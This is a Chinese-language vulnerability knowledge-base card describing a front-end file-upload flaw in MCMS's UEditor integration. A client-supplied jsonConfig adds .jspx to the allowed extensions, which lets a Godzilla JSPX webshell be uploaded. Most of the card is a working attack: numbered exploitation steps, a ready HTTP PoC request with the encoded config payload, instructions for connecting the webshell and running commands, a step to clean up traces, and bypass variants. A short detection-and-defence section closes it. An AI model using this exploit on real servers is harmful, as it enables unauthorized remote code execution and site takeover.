---
id: web-generic-file-upload-mcms-ueditor-jsonconfig-allowfiles-jspx-rce
title: MCMS UEditor 前台 jsonConfig 覆盖上传配置：imageAllowFiles 加入 jspx 上传哥斯拉马 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: mcms-ueditor-jsonconfig-allowfiles-jspx-upload
aliases:
- MCMS UEditor jsonConfig
- editor.do 上传配置覆盖
- imageAllowFiles jspx
- UEditor 前台 getshell
- 哥斯拉 jspx 马
- MCMS 5.2.1 上传
tags:
- mcms
- java
- ueditor
- file-upload
- jspx
- getshell
- config-override
- frontend
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: 5.2.1、5.2.8（原文测试版本；新版仅对路径 normalize，后缀仍可控）
verification:
  verified_by: verifier-V805
  verified_at: '2026-11-15T07:58:50+08:00'
  notes: 已对照原文与图14-25核对：EditorAction#editor前台入口与RequestMapping（图14）、jsonConfig替换{ms.upload}并合并进configManager（图15）、imageAllowFiles加入.jspx的调试值（图15）、ActionMap uploadimage=1等case1-4进入Uploader（图17-21）、ConfigManager.getConfig取imageAllowFiles/imageFieldName/imagePathFormat（图22）、新版FileUtil.normalize三个pathFormat（图23）、editor.do上传test.jspx返回url（图24）、哥斯拉JavaDynamicPayload连接jspx执行whoami（图25）均吻合。原文未明确声称'无需认证'，卡内该表述为基于'前台接口'的推断；未实测。
---

## 一句话结论

MCMS 的 UEditor 前台入口 `/static/plugins/ueditor/{version}/jsp/editor.do` 把客户端传入的 `jsonConfig` 直接合并进 UEditor 配置；攻击者指定 `action=uploadimage`，在 jsonConfig 中把 `imageAllowFiles` 改为包含 `.jspx`、设置 `imageFieldName=upfile` 并控制 `imagePathFormat`，即可把哥斯拉 JSPX 马上传到 Web 可访问的 upload 目录；新版只对路径做 `FileUtil.normalize`，后缀仍由客户端控制，Tomcat 将 `.jspx` 当 JSP 解析，连接后 getshell。

## 原理

- **前台入口无需认证**：`EditorAction#editor` 映射在 `/static/plugins/ueditor/{version}/jsp/editor.do`，接收 `jsonConfig` 参数；它先把 `{ms.upload}` 替换为上传路径，解析 JSON，并对 `imagePathFormat`、`filePathFormat`、`videoPathFormat` 做 `FileUtil.normalize`（修复版），然后构造 `MsUeditorActionEnter(request, rootPath, jsonConfig, ...)`。
- **配置被客户端覆盖**：`MsUeditorActionEnter` 把用户 jsonConfig 的每个 key 直接 `put` 到 UEditor 的 `configManager` 配置对象（原本来自 `static/plugins/ueditor/1.4.3.3/jsp/config.json`）。即客户端可以覆盖 `imageAllowFiles`、`imageFieldName`、`imagePathFormat`、`imageMaxSize` 等字段。
- **action 选择上传类型**：`ActionEnter` 从请求参数 `action` 取动作名，由 `ActionMap` 映射为整数（`uploadimage`=1、`uploadscrawl`=2、`uploadvideo`=3、`uploadfile`=4、`catchimage`=5 等）；`invoke()` 进入 case 1–4 时执行 `conf = configManager.getConfig(actionCode); state = new Uploader(request, conf).doExec()`。
- **后缀白名单来自 jsonConfig**：`ConfigManager.getConfig` 用 `this.jsonConfig.getArray("imageAllowFiles")` 作为允许后缀、`imageFieldName` 作为表单字段名、`imagePathFormat` 作为保存路径模板；因为全部来自客户端，加入 `.jspx` 即可通过 Uploader 的扩展名检查。
- **为什么是 jspx**：Tomcat 将 `.jspx` 按 JSP XML 文档编译执行；哥斯拉的 JavaDynamicPayload jspx 马可直接命令执行。原文在 5.2.1 演示了接口与配置覆盖，最新版（5.2.8）对三个 pathFormat 做 normalize 后仍可控制后缀，最终在 war 部署的 Tomcat 8.5.51 上用 jspx 马 getshell（Godzilla 连接 `/ms-mcms/upload/ueditor/jsp/upload/image/.../*.jspx` 执行 whoami）。
- **修复不完整**：只规范化路径，没有把 `imageAllowFiles`/`imageFieldName` 等服务端白名单从客户端配置中剥离，因此“上传后缀可控”这一根因仍在。

## 触发条件

- 目标 MCMS 版本存在 UEditor 插件前台入口（原文测试 5.2.1 与最新 5.2.8），`editor.do` 无需认证可达。
- upload 目录可被 Web 访问，容器（Tomcat）会把 `.jspx` 当 JSP 解析。
- 攻击者能上传 multipart 文件并控制 `jsonConfig` 与 `action` 参数。
- 目标未对 UEditor 配置合并做服务端白名单/禁用前端入口。

## 利用步骤

1. 探测 UEditor 路径：访问 `/ms-mcms/static/plugins/ueditor/1.4.3.3/jsp/editor.do`（版本号按目标静态资源确认），确认接口存在。
2. 构造 jsonConfig（URL 编码后作为参数）：把 `imageAllowFiles` 加入 `.jspx`，`imageFieldName` 设为上传表单字段名（如 `upfile`），`imagePathFormat` 指向可访问目录模板。
3. 准备 jspx payload（哥斯拉 JavaDynamicPayload 或自写 JSPX 命令马），文件名用 `test.jspx`。
4. 发送 multipart 请求：
   `POST /ms-mcms/static/plugins/ueditor/1.4.3.3/jsp/editor.do?jsonConfig=<URL编码JSON>&action=uploadimage`
   表单字段名与 jsonConfig 的 `imageFieldName` 一致，文件内容为 jspx 马。
5. 响应 JSON 返回 `state=SUCCESS` 与 `url`（形如 `/upload/ueditor/jsp/upload/image/20220906/xxxx.jspx`）；拼接域名访问确认马可解析。
6. 用哥斯拉连接该 URL（JavaDynamicPayload），执行 `whoami` 等命令；若路径被 normalize，调整 `imagePathFormat` 至仍可写且可访问的目录。
7. 清理上传文件与配置痕迹。

## PoC

```http
POST /ms-mcms/static/plugins/ueditor/1.4.3.3/jsp/editor.do?jsonConfig=%7B%22imageAllowFiles%22%3A%5B%22.png%22%2C%22.jpg%22%2C%22.jpeg%22%2C%22.gif%22%2C%22.bmp%22%2C%22.jspx%22%5D%2C%22imageFieldName%22%3A%22upfile%22%2C%22imagePathFormat%22%3A%22/ueditor/jsp/upload/image/%7Byyyy%7D%7Bmm%7D%7Bdd%7D/%7Btime%7D%7Brand%3A6%7D%22%7D&action=uploadimage HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

------WebKitFormBoundary...
Content-Disposition: form-data; name="upfile"; filename="test.jspx"
Content-Type: application/octet-stream

<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="1.2"><jsp:declaration>...哥斯拉 jspx payload...</jsp:declaration></jsp:root>
------WebKitFormBoundary...--
```

成功响应（原文）：

```json
{"original":"test.jspx","size":"2750","state":"SUCCESS","title":"1662425763820030509.jspx","type":".jspx","url":"/upload/ueditor/jsp/upload/image/20220906/1662425763820030509.jspx"}
```

随后哥斯拉连接 `http://target/ms-mcms/upload/ueditor/jsp/upload/image/.../*.jspx`，执行 `whoami` 返回 `desktop-glt052n\juju`。

## 变体与关联

- 同系统 zip slip 链：[[web-generic-file-upload-mcms-unzip-war-zip-slip-webapps]]；MCMS 模板 SSTI：[[web-generic-ssti-mcms-template-save-freemarker-execute]]；MCMS 上传黑名单 jspx/ADS 绕过：[[web-java-component-mcms-fileaction-upload-blacklist-jspx-ads]]。
- 其他 UEditor 上传问题：[[web-generic-file-upload-ueditor-default-whitelist-xml-xss]]、[[web-generic-file-upload-bosscms-ueditor-upload-extension-code-php]]。
- 变体：把 `action` 换为 `uploadfile`/`uploadvideo` 覆盖对应 `fileAllowFiles`/`videoAllowFiles`；把后缀换成 jsp/jspf；通过 `imagePathFormat` 控制落地目录；若路径 normalize 生效，尝试仍可访问的上传子目录。
- 通用模式：客户端配置覆盖服务端白名单（UEditor、富文本编辑器、上传插件）→ 任意后缀上传 → Web 可解析目录 getshell。

## 检测与防御

- 升级并修复 UEditor 集成：服务端固定 `allowFiles`/`fieldName`/路径模板，不合并客户端 jsonConfig；前台 editor 入口加认证或直接下线。
- 上传目录禁止脚本解析（Tomcat 配置仅允许静态资源、或反向代理拒绝 jsp/jspx），上传文件重命名并校验真实类型。
- WAF/日志检测 `jsonConfig` 中出现 `imageAllowFiles`、`jspx`、`jsp`、异常 `imagePathFormat`；监控 editor.do 的未认证上传与上传目录新增 jspx 文件。
- 禁止容器把用户上传目录当 Web 根；对已上传文件做定期扫描与隔离。
